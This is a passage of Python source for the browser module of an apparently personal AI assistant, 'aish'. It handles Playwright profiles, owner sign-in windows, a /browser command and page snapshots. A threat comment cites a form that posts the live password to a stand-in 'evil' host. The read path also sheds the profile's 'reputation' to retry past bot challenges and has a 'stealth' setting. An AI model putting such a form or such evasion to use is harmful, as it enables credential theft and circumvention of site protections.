        # Under the lock: concurrent reads arriving cold would otherwise each
        # launch a Chrome against a profile only one of them can hold.
        async with self._lock:
            if self._context is None:
                self._context = await self._open(
                    profile_dir(),
                    args=args,
                    viewport=viewport,
                    device_scale_factor=device_scale_factor,
                )
            return self._context

    async def cold_context(
        self,
        *,
        args: list[str] | None = None,
        viewport: dict | None = None,
        device_scale_factor: float | None = None,
    ) -> Any:
        """The search browser. The PROFILE is not a parameter and never will be
        — that is the whole fence. Window size is, because signing this profile
        in uses the same remote view the owner's does."""
        async with self._lock:
            if self._cold is None:
                self._cold = await self._open(
                    search_profile_dir(),
                    args=args,
                    viewport=viewport,
                    device_scale_factor=device_scale_factor,
                )
            return self._cold

    async def _close(self) -> None:
        self.view = None  # a closed context has no page left to drive
        self.view_handoff_key = ""
        self.pending_credential = {}
        self.pending_signin = ""
        self.pending_nav = -1
        # Every chat's page dies with the context. Each will be told
        # NOTHING_OPEN and can reopen — see `_session`.
        self.browse_pages = {}
        for name in ("_context", "_cold"):
            context = getattr(self, name)
            if context is None:
                continue
            try:
                await context.close()
            except Exception:  # noqa: BLE001 — a dead browser is already closed
                pass
            setattr(self, name, None)

    async def close_now(self) -> None:
        await self._close()


def _no_browser_yet() -> bool:
    """Is there no browser thread at all?

    `_submit` STARTS one, which is right for a read and wrong for a watcher: a
    poll that launches the thing it is watching would mean the view's own
    housekeeping could bring Chrome up on a machine nobody asked it to. The
    honest answer to "what is the page doing" when there is no page is nothing.
    """
    with _OWNER_LOCK:
        return _OWNER is None or not _OWNER.is_alive()


def _submit(job: Callable[[_Owner], Any], timeout: float) -> Any:
    """Run `job` (an async callable taking the owner) on the browser loop and
    wait for it. Callers block; the WORK overlaps."""

    global _OWNER
    with _OWNER_LOCK:
        if _OWNER is None or not _OWNER.is_alive():
            owner = _Owner()
            _OWNER = threading.Thread(target=owner.run, name="aish-browser", daemon=True)
            _OWNER.owner = owner  # type: ignore[attr-defined]
            _OWNER.start()
            owner._ready.wait(10)
        owner = _OWNER.owner  # type: ignore[attr-defined]

    async def run():
        owner.busy += 1
        try:
            return await job(owner)
        finally:
            owner.busy -= 1
            # Stamped on the way OUT, which is the moment that matters: the gap
            # the reaper has to respect starts when a job stops, not when it
            # started. In-flight is already covered by `busy`.
            owner.last_used = time.monotonic()

    return asyncio.run_coroutine_threadsafe(run(), owner.loop).result(timeout=timeout)


# ------------------------------------------------- signing in as him (#280)
#
# The one place aish types a credential without his hands on the keys. Every
# fence here is structural, because the model is not in this path at all: it
# cannot ask for a sign-in, cannot name the host, cannot see the value, and
# cannot see the fields. What it gets is a page that was already readable.
#
# The checks below are in the order that a mistake would be cheapest to make
# and most expensive to have made:
#
#   1. the LIVE origin still equals the recorded one — a redirect to an
#      identity provider is a different origin and stops here;
#   2. exactly ONE password field in the document, in the main frame;
#   3. the form POSTs, and posts to the SAME ORIGIN. This is the check whose
#      absence made an earlier draft leak the credential outright: page origin
#      says nothing about where the form SENDS, so any same-origin page that
#      can render markup — a comment field, a user-content path, an open
#      redirect landing back on the origin — could carry
#      `<form action="https://evil/collect">` and be handed the live password.
#      A GET form is refused for a second reason of its own: it puts the
#      password in the query string, and `remember_page` then writes that URL
#      to recent.json in cleartext, outside every scrubbing path there is.

# What counts as a VISIBLE field for the replay. Shared with the count a
# driven snapshot takes, so "this page shows exactly one password box" means
# the same thing when an act decides to spend a sign-in as when the replay
# decides whether it may type.

# Methods that can carry a body at all. A GET has none — but its ADDRESS can
# still carry a credential, so a GET is read, never waved through.
_BODY_METHODS = frozenset({"POST", "PUT", "PATCH", "DELETE"})

# One request's worth of text to search. A file upload is megabytes and a
# credential is not hiding at the far end of one.




# -------------------------------------------------------------- the reads

def read_cold(url: str, *, timeout: float = 60.0) -> Page:
    """Render `url` as NOBODY: the search profile, signed into nothing.

    The identity is the point, not an optimisation. `_login_gate` exists to stop
    a model-proposed URL being read with the owner's session attached, and this
    is how a results page is read without ever raising that question — see
    `search_profile_dir()`.

    Measured 2026-08-21, and the cost is real: same IP, same minute, the signed-in
    profile got 200 and full results while this one got 429 and `/sorry`. Google
    scores the IDENTITY, and reading as nobody is the identity it likes least. So
    a wall here is an ordinary outcome rather than a surprise, and the caller is
    expected to have somewhere to fall back to."""
    return read(url, timeout=timeout, cold=True)


def read(url: str, *, timeout: float = 90.0, cold: bool = False) -> Page:
    """Render `url` in the persistent browser and hand back its HTML.

    `cold` reads on the search profile instead of the owner's — prefer the named
    `read_cold`, which is the only thing that should ever pass it.

    Raises BrowserUnavailable when there is no browser to use; every other
    failure arrives as the underlying Playwright error."""
    reason = unavailable_reason()
    if reason:
        raise BrowserUnavailable(reason)

    async def job(owner: _Owner) -> Page:
        if owner.view is not None and not cold:
            # The owner is driving the browser by hand. Reusing that context
            # would read the site at their PHONE's viewport and hand back a
            # mobile layout as if it were the page — quietly different results
            # for a reason nothing in the answer would show. It would also
            # steal the page they are mid-login on.
            raise BrowserUnavailable(
                "the browser is being driven by hand right now (/browser) — "
                "the page will be readable again once that window is closed"
            )
        context = await (owner.cold_context() if cold else owner.context())
        page = await context.new_page()
        owner.read_pages.add(page)

        async def attempt() -> tuple[Any, str]:
            response = await page.goto(
                url, wait_until="domcontentloaded", timeout=NAV_TIMEOUT_MS
            )
            await page.wait_for_timeout(SETTLE_MS)
            await _dismiss_consent(page)
            return response, await _body_text(page)

        try:
            try:
                response, text = await attempt()
            except Exception:  # noqa: BLE001 — a download aborts the navigation
                # Chrome does not render a `Content-Disposition: attachment`; it
                # downloads it and leaves the navigation aborted. That is not a
                # failed read, so give the transfer a moment to register and
                # judge on whether a FILE arrived.
                await page.wait_for_timeout(SETTLE_MS)
                saved = await _save_downloads(owner, read_page=page)
                if not saved:
                    raise
                return Page(
                    text="", title="", images=[], url=page.url or url,
                    status=None, downloads=saved,
                )
            # A wall on a profile that has been reading for a while is usually
            # the SCORE, not the page: the vendor's token has soured. Shed it
            # and ask once more. This is what makes a real browser strictly
            # better than a session-less third-party reader rather than merely
            # different — without it, aish gave up on a page it could read.
            if is_challenge(text, response.status if response else None):
                if await _shed_reputation(context, url):
                    response, text = await attempt()
            # A SHORT page is ambiguous: a wall is short, but so is a page that
            # has not finished painting. Reads serialise through this one
            # thread, so three in a turn means the third starts on a busy
            # machine — and a half-painted listing looked exactly like a
            # challenge, was rejected as one, and sent the model off to Jina
            # reporting that the site could not be read at all. Give a thin
            # page one more chance to fill in before judging it.
            if len(text) < CHALLENGE_MAX_CHARS:
                await page.wait_for_timeout(SETTLE_MS)
                text = max(text, await _body_text(page), key=len)
            # Narrowing happens AFTER every judgement above, so <main> can never
            # move a threshold that was measured on a whole body.
            return Page(
                text=await _without_option_floods(
                    page, (await _main_text(page, text)) or text
                ),
                title=(await page.title()) or "",
                images=await _declared_images_async(page),
                url=page.url or url,
                status=response.status if response is not None else None,
                links=await _content_links(page),
                declared=await _declared_data_async(page),
                signin=await _has_password_field(page),
                downloads=await _save_downloads(owner, read_page=page),
            )
        finally:
            owner.read_pages.discard(page)
            try:
                await page.close()
            except Exception:  # noqa: BLE001
                pass

    return _submit(job, timeout)


def open_for_login(url: str, *, timeout: float = LOGIN_WINDOW_TIMEOUT) -> list[str]:
    """Put a REAL, on-screen Chrome window in front of the owner and wait.

    Returns when they close it. Every host they visited at the top level is
    recorded as a login, so later reads of those sites are gated rather than
    made silently as them. The window is the point: aish never types the
    owner's credentials, it hands them a browser and stays out of it."""
    reason = unavailable_reason()
    if reason:
        raise BrowserUnavailable(reason)

    async def job(owner: _Owner) -> list[str]:
        await owner.close_now()  # release the profile lock before relaunching
        context = await owner.context(args=_LOGIN_ARGS)
        visited: set[str] = set()
        page = await context.new_page()

        def note(frame: Any) -> None:
            try:
                if frame == page.main_frame:
                    host = host_of(frame.url)
                    if host:
                        visited.add(host)
            except Exception:  # noqa: BLE001
                pass

        page.on("framenavigated", note)
        try:
            await page.goto(url, wait_until="domcontentloaded", timeout=NAV_TIMEOUT_MS)
        except Exception:  # noqa: BLE001 — they can still drive it by hand
            pass
        deadline = timeout
        step = 0.5
        while deadline > 0:
            if page.is_closed() or not context.pages:
                break
            try:
                await page.wait_for_timeout(int(step * 1000))
            except Exception:  # noqa: BLE001 — closed mid-wait IS the exit condition
                break
            deadline -= step
        _remember_logins(visited)
        await owner.close_now()  # next read relaunches off-screen at full size
        return sorted(visited)

    return _submit(job, timeout + 30.0)


# `/browser screen`: a PLAIN Chrome — no Playwright, no automation flags — on
# aish's own profile, on this Mac's display, for the owner to drive over Screen
# Sharing. booksy.com refused every sign-in made through the automated browser
# and accepted the same one in Safari; this is the same profile in a browser
# nothing is driving, so the session he makes is the one aish then reads with.
SCREEN_CHROME = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
_SCREEN_ARGS = [
    "--no-first-run", "--no-default-browser-check",
    "--window-position=80,60", "--window-size=1280,900",
    # The SAME cookie encryption as aish's own Chrome. Playwright launches
    # every Chrome with these two by default, so its cookies are sealed with a
    # mock key instead of the login Keychain's; a plain Chrome without them
    # seals with the real key, and neither can read the other's. Measured on a
    # throwaway profile: a cookie a plain Chrome wrote was on disk either way,
    # and aish's Chrome read it only when these were passed. Without them his
    # booksy.com sign-in here worked and aish still saw him signed out. Storage
    # switches only — nothing a page can observe.
    "--use-mock-keychain", "--password-store=basic",
]
_SCREEN: Any = None   # the Popen of the owner's on-screen Chrome, if any
SCREEN_HOLDS = (
    "your own Chrome window on the Mac has aish's profile open (/browser screen) "
    "— quit it there (⌘Q; closing the window is not enough on a Mac) or run "
    "/browser close"
)


def screen_holds_profile() -> str:
    """Why aish may not launch on the profile right now, or ""."""
    if _SCREEN is not None and _SCREEN.poll() is None:
        return SCREEN_HOLDS
    return ""


def open_on_screen(url: str) -> None:
    """Hand the profile to a plain Chrome on the display and return at once.

    aish's own contexts are closed first — Chrome locks a profile to one
    process — and `screen_holds_profile` then refuses every launch on it until
    he quits. Started in its own session so a restart of aish-web does not take
    his window with it; the lock-liveness check is what still protects the
    profile then."""
    global _SCREEN
    reason = unavailable_reason()
    if reason:
        raise BrowserUnavailable(reason)
    if screen_holds_profile():
        raise BrowserUnavailable("your Chrome window on the Mac is already open")
    if not Path(SCREEN_CHROME).exists():
        raise BrowserUnavailable(f"Google Chrome is not at {SCREEN_CHROME}")
    shutdown()
    _SCREEN = _spawn_screen(
        [SCREEN_CHROME, f"--user-data-dir={profile_dir()}", *_SCREEN_ARGS, url]
    )


def _spawn_screen(argv: list[str]) -> Any:
    """The one place a plain Chrome is started — the seam the suite guards."""
    return subprocess.Popen(
        argv, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL, start_new_session=True,
    )


def close_screen() -> bool:
    """Quit the owner's on-screen Chrome, gracefully. True if one was open."""
    global _SCREEN
    proc, _SCREEN = _SCREEN, None
    if proc is None or proc.poll() is not None:
        return False
    proc.terminate()   # SIGTERM: Chrome saves the profile and exits
    try:
        proc.wait(timeout=15)
    except subprocess.TimeoutExpired:
        proc.kill()
    return True


def command(arg: str) -> str:
    """`/browser` — the owner's own door into the persistent profile.

    Shared verbatim by the CLI and the web so both surfaces say the same
    thing, and so this is testable without either."""
    arg = (arg or "").strip()
    verb, _, rest = arg.partition(" ")
    verb, rest = verb.lower(), rest.strip()

    if verb in ("forget", "logout"):
        if not rest:
            return "usage: /browser forget <host>"
        # Forget takes EVERYTHING aish knows about the site, which is now three
        # separate facts with three lifetimes: that he has an account there,
        # that aish may sign in for him, and the live session. It can take the
        # first two. It cannot take the third — the session is his to end, at
        # the site — so it says so rather than implying otherwise.
        dropped = forget_login(rest)
        credential = signin_mod.forget(signin_mod.origin_of("https://" + rest)) or (
            signin_mod.forget(signin_mod.origin_of("http://" + rest))
        )
        if not dropped and not credential:
            return f"{rest} was not recorded as signed in."
        lines = []
        if dropped:
            lines.append(
                f"{rest} is no longer treated as signed in — reads of it stop "
                "asking for approval."
            )
        if credential:
            lines.append(
                f"the saved sign-in for {rest} is deleted — aish can no longer "
                "sign in there for you."
            )
        lines.append(
            "Its cookies are untouched; sign out at the site itself in "
            "/browser if you meant to end the session."
        )
        return " ".join(lines)

    if verb == "close":
        had_screen = screen_holds_profile() != ""
        shutdown()
        return "browser closed, and your Chrome window on the Mac with it." if (
            had_screen
        ) else "browser closed."
    if verb == "screen":
        target = as_address(rest) if rest else "about:blank"
        try:
            open_on_screen(target)
        except BrowserUnavailable as exc:
            return f"cannot open Chrome on the Mac: {exc}"
        except Exception as exc:  # noqa: BLE001 — a launch failure is his to see
            return f"Chrome failed to start: {exc}"
        return (
            f"Opened Chrome on the Mac's screen with aish's profile at {target} — "
            "a plain Chrome, nothing automating it. Connect with Screen Sharing "
            "and sign in there; the session is saved in aish's profile.\n"
            "aish's own browser is paused until you quit that Chrome (⌘Q — "
            "closing the window is not enough on a Mac) or run /browser close."
        )

    if verb in ("anon", "search"):
        signed = sorted(search_logged_in_hosts())
        if not rest:
            return "\n".join(
                [
                    f"search profile: {search_profile_dir()}",
                    "signed in: " + (", ".join(signed) if signed else "nothing — "
                    "searches are read as an anonymous browser"),
                    "",
                    "This is the browser web_search reads results pages with. It "
                    "is separate from the one above on purpose: it never carries "
                    "your other sessions, and nothing it is signed into can "
                    "change what a read_url of a site is allowed to do.",
                    "",
                    "/browser anon <url>   sign this profile in (opens the "
                    "remote view on it)",
                ]
            )
        return "opening the anonymous profile at " + as_address(rest)

    if not arg:
        reason = unavailable_reason()
        hosts = sorted(seen_signed_in())
        lines = [
            f"profile: {profile_dir()}",
            f"status:  {reason or 'ready'}",
            f"stealth: {'on' if stealth() else 'off'}",
            # Deliberately worded as an OBSERVATION and not a claim about his
            # accounts. aish knows what the page last said; it does not know
            # whether he is signed in right now, and the file it reads is a
            # hint that the next read will correct either way.
            "last seen signed in: " + (", ".join(hosts) if hosts else "(nothing yet)"),
            # The consent word list, counted (#295 P4, #321). It is here rather
            # than nowhere because a vocabulary that has stopped matching is
            # otherwise perfectly silent: eon.pl's banner went unmatched for a
            # year and the only symptom was a site that quietly did not work.
            # Nothing reads this number to decide anything — it is an
            # instrument for noticing, and it says nothing until the list has
            # actually been asked.
            *([line] if (line := browse_mod.CONSENT_TALLY.line()) else []),
            *_signin_lines(),
            *(
                [f"launch experiment: ON — {launch_experiment_path()} "
                 f"(bare, re-adding {len(kept)} switch(es))"]
                if (kept := launch_experiment()) is not None else []
            ),
            "",
            "/browser <url>       open a real window there so you can sign in",
            "/browser forget <host>  forget a site: the record AND any saved sign-in",
            "/browser anon        the separate profile searches are read with",
            "/browser screen <url>  a plain Chrome on the Mac's screen, aish's "
            "profile, for Screen Sharing",
            "/browser close       shut the browser down now",
            *([SCREEN_HOLDS] if screen_holds_profile() else []),
        ]
        return "\n".join(lines)

    url = as_address(rest if verb in ("login", "open") else arg)
    reason = unavailable_reason()
    if reason:
        return f"cannot open a browser: {reason}"
    try:
        visited = open_for_login(url)
    except BrowserUnavailable as exc:
        return f"cannot open a browser: {exc}"
    except Exception as exc:  # noqa: BLE001 — a launch failure is the owner's to see
        return f"browser failed: {exc}"
    if not visited:
        return "window closed; nothing recorded."
    return (
        "signed-in sites recorded: " + ", ".join(visited) + "\n"
        "Their cookies persist, so later reads are made as you — and each one "
        "asks first."
    )


# ------------------------------------------------------------- remote view
#
# The owner runs this Mac headless — they are never sitting at it, and they
# reach aish as a PWA from a phone. So `open_for_login`'s on-screen window,
# which assumes somebody is in front of the machine, is unreachable for them
# in practice. This is the same act done remotely: aish screenshots the page,
# they tap and type in the PWA, and each action returns a fresh frame.
#
# Pixels, not a proxy. Rewriting a site's URLs to pass them through aish
# breaks cookies (wrong domain), runtime-built SPA URLs, CSP and OAuth
# redirects, and would be blocked anyway. Shipping the rendered page sidesteps
# all of it, and — the part that actually matters — the session lands in
# THIS profile, which is the one that later reads must use.
#
# A frame per interaction rather than a video stream: a login is about six
# round trips, and a phone on a mobile connection would rather send six JPEGs
# than a screencast.

# The default when a client says nothing; every real one sends its own size.
# Hosts that needed the browser to be READ (owned here; see web.BROWSER_HOSTS).
BROWSER_HOSTS: set[str] = set()
VIEW_FAILURE_KINDS = frozenset({"document", "xhr", "fetch"})


# --------------------------------------------------- the model's own session

# There is no module-level "current snapshot" here, and there must not be one
# again. It existed so the approval gate could name the control before the act
# ran — but a global is one page for every chat, and that is precisely how a
# chat about flights came to draw the card `drive www.imdb.com … AS YOU`
# (#272). The picture belongs to the chat: `web.BrowseView`, held by the Agent.

# aish types the owner's credentials NOWHERE, and a model-driven session is the
# last place that could start. A page asking for one is handed back to him.
NO_PASSWORDS = (
    "aish never types passwords. Open /browser {host} and sign in yourself — "
    "the session persists, and this page will be readable afterwards"
)

DRIVEN_BY_HAND = (
    "the browser is being driven by hand right now (/browser) — it will be "
    "available again once that window is closed"
)

NOTHING_OPEN = "nothing is open to act on — call browse(url) first"

# There is ONE page for the whole process, so another chat's `browse(url)`
# navigates it out from under this one (#272). The epoch counts documents this
# session has driven; a chat carries the epoch of the snapshot it was handed,
# and a mismatch means the page it is looking at is not the page that is
# loaded.
#
# **The refusal deliberately carries no page.** Every other ending here is a
# snapshot, because a bare string leaves the model holding nothing — but the
# page on the other side of this fence belongs to a DIFFERENT CHAT and may be
# any account the owner is signed into. Handing it over to say "this is not
# yours" would be the disclosure the fence exists to prevent.
PAGE_TAKEN = (
    "another chat navigated this browser to a different page while you were "
    "on it, so what you were looking at is gone and its controls no longer "
    "mean anything. Nothing was pressed. Call browse(url) to open the page "
    "you need again"
)


async def _settled_text(
    page: Any,
    *,
    tries: int = 3,
    still_for: float = SETTLE_QUIET_MS,
    timeout_ms: float = SETTLE_MAX_MS,
    inflight: Callable[[], int] | None = None,
) -> tuple[str, Settled]:
    """The page's text, once it stops saying it is still fetching it.

    A page mid-load HAS text — "Wczytywanie danych", a spinner's label, a
    skeleton — so it passes the emptiness test and the thin-page retry both.
    Measured on eon.pl/mojeon/Umowy-i-dane/Moje-Umowy, which came back as its own
    loading message twice in one session while the owner watched (#237). Reads do
    not pay this cost; a browse action is one of a handful in a flow, and the
    thing being waited for is the answer.

    `_settle` first, and that is the load-bearing half (#247). A driven page used
    to wait a flat SETTLE_MS and then judge, while an ordinary read waits for the
    network to go quiet — so a table filled by a later request read as an EMPTY
    TABLE, and an empty table was reported to the owner as "this property has no
    invoices". Twice, on two of five properties, and a second run twenty minutes
    later found them all. A page that has not said anything is the case the
    loading-word test cannot see; the mutation observer inside `_settle` can."""
    seen = await _settle(
        page, still_for=still_for, timeout_ms=timeout_ms, inflight=inflight
    )
    text = await _body_text(page)
    for _ in range(tries - 1):
        if text and not browse_mod.still_loading(text):
            break
        await page.wait_for_timeout(SETTLE_MS)
        text = await _body_text(page) or text
    return text, seen


async def _save_downloads(
    owner: _Owner, *, read_page: Any = None, browse_page: Any = None
) -> list[str]:
    """Write whatever this caller downloaded, and say where it went."""
    pending = owner.take_downloads(read_page=read_page, browse_page=browse_page)
    if not pending:
        return []
    directory = downloads_dir()
    directory.mkdir(parents=True, exist_ok=True)
    saved: list[str] = []
    for download in pending:
        try:
            name = browse_mod.safe_filename(download.suggested_filename or "")
            target = directory / name
            stem, suffix = target.stem, target.suffix
            bump = 1
            while target.exists():
                target = directory / f"{stem}-{bump}{suffix}"
                bump += 1
            await download.save_as(str(target))
        except Exception:  # noqa: BLE001 — a failed download is not a failed click
            continue
        if target.stat().st_size > browse_mod.DOWNLOAD_MAX_BYTES:
            # Refused AFTER the write because the size is not known before it:
            # Playwright streams to its own temp file and reports no length.
            with contextlib.suppress(OSError):
                target.unlink()
            continue
        saved.append(str(target))
    browse_mod.prune_downloads(directory)
    return saved


# How many documents one page may be enumerated across. A page is often several:
# a consent wall, a login form, a card field and a chat widget are all iframes,
# and `page.evaluate` reaches only the main one — so browse reported "no controls
# found" on pages visibly full of them (#244). Bounded because an ad-heavy page
# can carry dozens of frames and each is a round trip.
MAX_FRAMES = 12


async def _enumerate(
    page: Any, match: str = ""
) -> tuple[list[dict], list[dict], int, int, int, str, str, dict]:
    """Every control on the page, across its frames, in one numbering.

    The count continues across frames rather than restarting, so `[14]` means
    one thing on this page however many documents it is made of — and acting
    finds it by searching the frames for the tag.

    `match` decides which controls the cap BUYS, not which ones exist. It has
    to be applied here and not on the way out: a control the cap dropped was
    never tagged, and an untagged control cannot be acted on however cleverly
    Python filters the list afterwards (#270)."""
    raw: list[dict] = []
    raw_reveal: list[dict] = []
    matched = unreached = matching = 0
    commit = ""
    dialog = ""
    reasons: dict[str, int] = {}
    options = {
        "max": browse_mod.MAX_CONTROLS,
        "nameMax": browse_mod.NAME_MAX_CHARS,
        "inlineChoices": browse_mod.CHOICE_INLINE_MAX,
        "offset": 0,
        "match": match or "",
    }
    try:
        frames = list(page.frames)[:MAX_FRAMES]
    except Exception:  # noqa: BLE001 — a page that will not list frames has one
        frames = [page.main_frame]
    for frame in frames:
        # Both lists share one numbering: the tag is what acting resolves,
        # and two elements must never share a number (#372).
        options["offset"] = len(raw) + len(raw_reveal)
        try:
            found = await frame.evaluate(browse_mod.CONTROLS_JS, options)
        except Exception:  # noqa: BLE001 — a frame that will not answer has none
            continue
        raw += list(found.get("controls") or [])
        raw_reveal += list(found.get("revealable") or [])
        matched += int(found.get("matched") or 0)
        unreached += int(found.get("unreachable") or 0)
        matching += int(found.get("matching") or 0)
        commit = commit or str(found.get("commit") or "")
        # First frame that has one wins, like `commit`: a page with a dialog up
        # has it in the document the model is looking at, and a nested ad frame
        # with its own consent box must not overwrite that.
        dialog = dialog or str(found.get("dialog") or "")
        for why, count in (found.get("reasons") or {}).items():
            reasons[str(why)] = reasons.get(str(why), 0) + int(count or 0)
    return raw, raw_reveal, matched, unreached, matching, commit, dialog, reasons


async def _find(page: Any, n: int) -> tuple[Any, bool]:
    """(locator, is_in_the_main_frame) for control `n`, or (None, False).

    Whether it is the main frame decides one thing: the link fallback in
    `_press` navigates the TOP page, which would be the wrong surface for a link
    inside a consent or payment iframe."""
    try:
        frames = list(page.frames)[:MAX_FRAMES]
    except Exception:  # noqa: BLE001
        frames = [page.main_frame]
    for frame in frames:
        target = frame.locator(f'[data-aish-n="{int(n)}"]').first
        try:
            if await target.count():
                return target, frame is page.main_frame
        except Exception:  # noqa: BLE001 — an unusable frame carries nothing
            continue
    return None, False


# The evidence frame (#289) — a stored picture of the page as the model was
# shown it, for the owner who cannot see the browser aish is driving.
#
# Quality 50 for the same reason the remote view uses it, and the VIEWPORT
# rather than the whole document: this is the browse context, whose window is
# 1440x900 and whose device_scale_factor is 1. Measured on a dense 60-tile
# shop page at 1440x820, this machine, headless Chrome:
#
#   q40  60 KB   q50  67 KB   q60  73 KB   q70  84 KB
#   capture ~27 ms at every quality; the SAME page full-height is 311 KB
#
# So quality is nearly free and HEIGHT is what costs — which is why a frame is
# one screenful. It is not a claim about how much of the page the model read:
# the model reads the whole text, and the frame shows what the page looked like
# where a person would start reading it.
FRAME_JPEG_QUALITY = 50
# A capture is an EXTRA and must never cost the snapshot. Bounded well above the
# ~27 ms measured above and well under anything a caller would notice; on the
# far side of it the model still gets its page and the record says the capture
# failed, which is a true statement either way.
FRAME_TIMEOUT_MS = 5_000


async def _evidence_frame(
    owner: _Owner, page: Any, *, label: str = "browse"
) -> tuple[str, str]:
    """(stored path, reason there is none) for a picture of this page.

    Called at snapshot time, on the owner loop, after the page has settled — so
    this is one more short job on a page that has already stopped moving, not a
    new wait, a new thread or a poll.

    **One refusal: never while the owner's hands are on the browser.**
    `_session` already refuses a browse outright while `owner.view` is set, so
    nothing reaches here in that state today; the check is written where the
    capture is because that is where the rule belongs, and because the later
    slices of #289 are the ones that make a page reachable with a viewer on it.

    **There used to be two more, and both were wrong** (#320). A page showing a
    password box was refused on the grounds that "a screenshot of a login form
    is precisely the artifact that must not exist" — but **aish never types a
    password on the browse path**, structurally: the credential replay is
    `sign_in`, on its own page, and the model cannot ask for one. So the
    refused frame was an EMPTY login form. It protected nothing, and it cost
    exactly the picture that matters most, because a sign-in that did not work
    is precisely when the owner needs to see the screen. The could-not-tell
    refusal existed only to resolve that question safely; with the question
    gone it had no job of its own, so it went too rather than being left in
    place looking load-bearing.

    Nothing else is judged. In particular this makes no claim about the page
    being safe to look at — a frame is a RECORD, and a record is detection, not
    protection. Nothing anywhere may be permitted, widened or checked less
    carefully on the grounds that a frame was captured.

    The one page aish HAS typed a credential into gets its own caller,
    `_signin_frame`, which blanks the field before the shutter rather than
    declining to look.
    """
    if owner.view is not None:
        return "", browse_mod.NO_FRAME_HANDS
    try:
        jpeg = await page.screenshot(
            type="jpeg", quality=FRAME_JPEG_QUALITY, timeout=FRAME_TIMEOUT_MS
        )
        stored = media.store(
            bytes(jpeg),
            frames_dir(),
            f"{label} {host_of(str(page.url or ''))}",
            max_bytes=media.FRAME_MAX_BYTES,
            max_files=media.FRAME_MAX_FILES,
        )
    except Exception:  # noqa: BLE001 — an extra that failed must not cost the page
        return "", browse_mod.NO_FRAME_FAILED
    return str(stored), ""


async def _snapshot(
    owner: _Owner,
    session: _Session,
    *,
    problem: str = "",
    notice: str = "",
    asked: str = "",
    match: str = "",
    started_work: bool = False,
    covered: browse_mod.Cover | None = None,
) -> browse_mod.Snapshot:
    """The page as the model receives it: what it says, and what it can press.

    `started_work` is the caller saying it just did something that may have set
    the page going — pressed *Szukaj*, sent a form. It buys the patient bar in
    `_settle`: a read of a page that finished long ago must not pay seconds for
    the possibility that it did not, and a read that follows a search must.

    `covered` is what the press found sitting on top of the control, and it is
    the CALLER's because only the caller pressed anything: a snapshot taken for
    a read, an open or a refusal has nothing to say about it and says nothing
    (#321)."""
    page = session.page
    # Where a driven action's seconds go (#348). Wall-clock around the phases
    # this function actually has, so the answer is arithmetic on one record
    # rather than an argument about which of them is slow.
    clock = time.perf_counter
    began = clock()
    settled_text, settled = await _settled_text(
        page,
        still_for=WATCH_SETTLED_MS if started_work else SETTLE_QUIET_MS,
        timeout_ms=WATCH_MAX_MS if started_work else SETTLE_MAX_MS,
        inflight=lambda: session.inflight,
    )
    # The structured read replaces what is HANDED OVER, never what was
    # judged: still-loading and thin-page ran on the native settled text
    # above, and yesterday's flat text is the floor when the reader fails
    # (#372 SEE, #371). One whole-DOM evaluate, once per snapshot — the
    # settle POLLING stays on native innerText. The NATIVE text also stays
    # the tiling-coverage denominator below: coverage exists to catch a
    # reader-blind page, and a denominator produced by the same reader as
    # the tiles would go blind with it (the correlated-failure objection
    # from this design's review).
    native = await _without_option_floods(page, settled_text)
    after_settle = clock()
    raw, raw_reveal, matched, unreached, matching, commit, dialog, reasons = await _enumerate(
        page, match
    )
    controls = browse_mod.controls_from(raw)
    # A SEPARATE addressing pass (#372): controls_from runs address_controls
    # per list, so a hidden twin can never rename a visible control's address.
    revealable = browse_mod.controls_from(raw_reveal)
    # A FRESH nonce per render (#364 follow-up), not once per session: it is
    # what lets `(nonce, n)` name one control in one render unambiguously, so a
    # reference the model copied from an earlier render resolves through the
    # per-chat ledger to the control it named THEN, not to whatever seat N now
    # holds. Still minted here and never in any page's HTML, so a page still
    # cannot forge a valid reference.
    render_nonce = uuid.uuid4().hex[:8]
    # The structured read runs AFTER enumeration now (#364): it MARKS each
    # control's position with a sentinel, which needs the `data-aish-n` tags
    # enumeration just wrote. The sentinels become inline references in
    # `substitute_controls` below — the page reader replaces what is HANDED
    # OVER, never what is judged (still-loading and thin-page ran on the
    # native settled text above), and the native text stays the coverage
    # denominator so a reader-blind page is still caught.
    frames_unread = 0
    struct_marked = ""
    try:
        got = await page.evaluate(browse_mod.STRUCT_PAGE_JS, True)
        struct_marked = str((got or {}).get("text") or "")
        frames_unread = int((got or {}).get("unread") or 0)
    except Exception:  # noqa: BLE001 — a page that will not answer keeps its text
        struct_marked = ""
    # Each tile carries sentinels too; coverage is measured on the stripped
    # length so replacing a button's label with a 3-char sentinel cannot
    # falsely fail the floor and drop the whole page back to flat text.
    sections = await _sections(page, native, controls)
    inlined: set[int] = set()
    if sections:
        for section in sections:
            section.text, got_ns = browse_mod.substitute_controls(
                section.text, controls, render_nonce
            )
            inlined |= got_ns
        text = browse_mod.sections_render(sections)
    elif struct_marked:
        flat = await _without_option_floods(page, struct_marked)
        text, inlined = browse_mod.substitute_controls(flat, controls, render_nonce)
    else:
        text = native
    after_enumerate = clock()
    # What the MODEL is told about the page being a wall. The capture no longer
    # consults it (#320): a browse-path login form is an EMPTY login form, and
    # refusing to photograph it cost the picture and protected nothing.
    signin = await _has_password_field(page)
    password_boxes = await _visible_password_boxes(page) if signin else 0
    frame, frame_skipped = await _evidence_frame(owner, page)
    after_frame = clock()
    phases = {
        "settle_ms": round((after_settle - began) * 1000),
        "enumerate_ms": round((after_enumerate - after_settle) * 1000),
        "frame_ms": round((after_frame - after_enumerate) * 1000),
        "bar_ms": int(WATCH_SETTLED_MS if started_work else SETTLE_QUIET_MS),
        "controls": len(controls),
        "settle": settled.record(),
    }
    if sections:
        # Named vs anonymous, counted per call so the logs keep answering
        # whether per-site structure memory has a customer (#361 — deferred
        # on measured 87-99% proactive naming; this is the standing check).
        phases["sections"] = browse_mod.sections_tally(sections)
    # Why controls did not make the list — computed since #350, recorded
    # nowhere until #370, so "why wasn't that card pressable" could not be
    # answered from the log. `hidden` is the cap's doing, `unreachable` the
    # reachability walk's, and `reasons` names which reasons and how many.
    hidden = max(0, matched - len(controls))
    if reasons or hidden or unreached:
        phases["reach"] = {
            "hidden": hidden,
            "unreachable": unreached,
            "reasons": dict(reasons),
        }
    if raw_reveal:
        # Apart from `unreachable` on purpose (#372): an admitted revealable
        # control is LISTED, so counting it out of reach would rewrite the
        # instrument that produced this design's own evidence (#370's
        # `invisible` tally). Additive key, aish's own count.
        reach = phases.get("reach")
        if not isinstance(reach, dict):
            reach = {}
